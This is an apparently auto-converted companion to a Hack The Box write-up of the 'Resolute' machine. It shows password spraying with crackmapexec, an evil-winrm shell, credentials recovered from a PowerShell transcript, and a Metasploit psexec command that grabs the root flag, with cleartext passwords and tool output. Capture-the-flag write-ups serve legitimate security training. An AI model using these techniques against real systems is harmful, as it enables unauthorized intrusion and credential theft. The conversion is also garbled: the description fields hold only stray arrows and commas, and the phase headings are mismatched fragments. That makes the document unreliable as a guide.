# Resolute - Write-up

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-8D2A6159DE61F016`
> Repository: Hackplayers/hackthebox-writeups
> Original path: machines/Resolute/resolute-HTB-WU-noraj.pdf
> Source: https://github.com/Hackplayers/hackthebox-writeups/blob/6c1bba2965dc180fdb7d2287ff8e48780c565aa4/machines/Resolute/resolute-HTB-WU-noraj.pdf
> License: GPL
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `networking`
**Platform:** Unknown
**Difficulty:** 

## Description

, → , → , → , → , → , → , → → , → , → , → , → , → , → , , → , →

## Concept

, → , → , → , → , → , → , → → , → , → , → , → , → , → , , → , →

## Objective

Reproduce the documented solution for Resolute - Write-up and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- We have what seems a default password and a list of users.
- accounts (password spraying).
- 2020-08-06
- with a promising text file inside:

## Tools

nmap, python, strings, file, smbclient, crackmapexec, evil-winrm

## Phases

### analysis: We have what seems a default password and a list of users.

, →

**Expected:** index: 0x10a9 RID: 0x457 acb: 0x00000210 Account: marko Name: Marko Novak
Desc: Account
created. Password set to Welcome123!

### analysis: accounts (password spraying).

→ , → , → , , → , →

**Expected:** $ cme smb {target_ip} -u ./usernames.txt -p 'Welcome123!'
SMB
{target_ip}
445
RESOLUTE
[*] Windows Server 2016 Standard 14393 x64
(name:RESOLUTE) (domain:MEGABANK) (signing:True) (SMBv1:True)
...
SMB
{target_ip}
445
RESOLUTE
[-] MEGABANK\abigail:Welcome123!
STATUS_LOGON_FAILURE
...
SMB
{target_ip}
445
RESOLUTE
[-] MEGABANK\angela:Welcome123!
STATUS_LOGON_FAILURE
...
SMB
{target_ip}
445
RESOLUTE
[-] MEGABANK\annette:Welcome123!
STATUS_LOGON_FAILURE
...
SMB
{target_ip}
445
RESOLUTE
[-] MEGABANK\annika:Welcome123!
STATUS_LOGON_FAILURE

### analysis: 2020-08-06

→ , → , , → , → , → , → , → , →

**Expected:** SMB
{target_ip}
445
RESOLUTE
[-] MEGABANK\claire:Welcome123!
STATUS_LOGON_FAILURE
...
SMB
{target_ip}
445
RESOLUTE
[-] MEGABANK\claude:Welcome123!
STATUS_LOGON_FAILURE
...
SMB
{target_ip}
445
RESOLUTE
[-] MEGABANK\felicia:Welcome123!
STATUS_LOGON_FAILURE
...
SMB
{target_ip}
445
RESOLUTE
[-] MEGABANK\fred:Welcome123!
STATUS_LOGON_FAILURE
...
SMB
{target_ip}
445
RESOLUTE
[-] MEGABANK\Guest:Welcome123!
STATUS_LOGON_FAILURE
...
SMB
{target_ip}
445
RESOLUTE
[-] MEGABANK\gustavo:Welcome123!
STATUS_LOGON_FAILURE
...
SMB
{target_ip}
445
RESOLUTE
[-] MEGABANK\marcus:Welcome123!
STATUS_LOGON_FAILURE
...
SMB
{target_ip}
445
RESOLUTE
[-] MEGABANK\marko:Welcome123!
STATUS_LOGON_FAILURE
...
SMB
{target_ip}
445
RESOLUTE
[+] MEGABANK\melanie:Welcome123!

### analysis: with a promising text file inside:

→ , , →

**Expected:** *Evil-WinRM* PS C:\Users\melanie> type
../../PSTranscripts/20191203/PowerShell_transcript.RESOLUTE.OJuoBGhU.20191203063201.txt
...
**********************
Windows PowerShell transcript start
Start time: 20191203063201
Username: MEGABANK\ryan
RunAs User: MEGABANK\ryan
Machine: RESOLUTE (Microsoft Windows NT 10.0.14393.0)
Host Application: C:\Windows\system32\wsmprovhost.exe -Embedding
Process ID: 2800
PSVersion: 5.1.14393.2273
PSEdition: Desktop
PSCompatibleVersions: 1.0, 2.0, 3.0, 4.0, 5.0, 5.1.14393.2273
BuildVersion: 10.0.14393.2273
CLRVersion: 4.0.30319.42000
WSManStackVersion: 3.0
PSRemotingProtocolVersion: 2.3
SerializationVersion: {target_ip}
**********************
Command start time: 20191203063455
**********************
PS>TerminatingError(): "System error."
>> CommandInvocation(Invoke-Expression): "Invoke-Expression"
>> ParameterBinding(Invoke-Expression): name="Command"; value="-join($id,'PS
',$(whoami),'@',$env:computername,' ',$((gi $pwd).Name),'> ')
...
if (!$?) { if($LASTEXITCODE) { exit $LASTEXITCODE } else { exit 1 } }"
>> CommandInvocation(Out-String): "Out-String"
>> ParameterBinding(Out-String): name="Stream"; value="True"
**********************
Command start time

### analysis: be reset every minutes.

→ ,

```python
- due to change freeze, any system changes (apart from those to the administrator account)
will be automatically reverted within 1 minute
```

**Expected:** $ evil-winrm -i {target_ip} -u ryan -p 'Serv3r4Admin4cc123!'
...
Evil-WinRM shell v2.3
...
Info: Establishing connection to remote endpoint
...
*Evil-WinRM* PS C:\Users\ryan> type Desktop/note.txt
Email to team:

### analysis: if there are some interesting shares:

, → , →

**Expected:** $ cme smb {target_ip} -u ryan -p 'Serv3r4Admin4cc123!' --shares
SMB
{target_ip}
445
RESOLUTE
[*] Windows Server 2016 Standard 14393 x64
(name:RESOLUTE) (domain:MEGABANK) (signing:True) (SMBv1:True)
...
SMB
{target_ip}
445
RESOLUTE
[+] MEGABANK\ryan:Serv3r4Admin4cc123!
(Pwn3d!)
...
SMB
{target_ip}
445
RESOLUTE
[+] Enumerated shares
SMB
{target_ip}
445
RESOLUTE
Share
Permissions
Remark
SMB
{target_ip}
445
RESOLUTE
-----
-----------
------

### analysis: BlackArch

, → , → , → , → , → , → , → → , → , → , → , → , → , → , , → , →

**Expected:** msf5 auxiliary(admin/smb/psexec_command) > options
...
Module options (auxiliary/admin/smb/psexec_command):
...
Name
Current Setting
Required Description
...
----
---------------
-------- -----------
...
COMMAND
copy C:\Users\Administrator\Desktop\root.txt
C:\Users\ryan\Videos\noraj.txt yes
The command you want to execute on the remote
...
host
...
RHOSTS
{target_ip}
yes
The target host(s), range CIDR identifier, or hosts file with syntax
...
'file:'
...
RPORT
445
yes
The Target port
...
SERVICE_DESCRIPTION
no
Service description to to be used on target for pretty listing
...
SERVICE_DISPLAY_NAME
no
The service display name
...
SERVICE_NAME
no
The service name
...
SMBDomain
MEGABANK
no
The Windows domain to use for authentication
...
SMBPass
Serv3r4Admin4cc123!
no
The password for the specified username
...
SMBSHARE
C$
yes
The name of a writeable share on the server
...
SMBUser
ryan
no
The username to authenticate as
...
THREADS
1
yes
The number of concurrent threads (max one per host)
...
WINPATH
Users\ryan\Videos
yes
The name of the remote Windows directory

## Source

- Repository: `Hackplayers/hackthebox-writeups`
- Path: `machines/Resolute/resolute-HTB-WU-noraj.pdf`
- Commit: `6c1bba2965dc180fdb7d2287ff8e48780c565aa4`
- URL: https://github.com/Hackplayers/hackthebox-writeups/blob/6c1bba2965dc180fdb7d2287ff8e48780c565aa4/machines/Resolute/resolute-HTB-WU-noraj.pdf

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
